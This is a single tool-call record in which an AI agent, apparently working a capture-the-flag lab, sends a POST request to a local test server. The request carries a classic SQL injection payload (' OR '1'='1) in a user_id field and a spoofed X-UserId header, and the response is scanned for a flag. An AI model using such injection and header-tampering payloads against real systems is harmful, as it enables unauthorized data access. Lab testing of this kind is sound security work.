# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 测试SQL注入payload与Header篡改组合","directly_call_identifier":"fuzz_user_id_sqli_header","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-UserId: 99999","https":"auto","keyword":"flag","method":"POST","post-params":"username=test\u0026password=test\u0026user_id=10032%27%20OR%20%271%27%3D%271","redirect-times":3,"regexp-match":"(flag\\{|CTF|admin|error|sql|syntax|Welcome|John|Jane)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32783/password/test"},"next_movements":[{"id":"vuln_verify","op":"doing"}]}
```

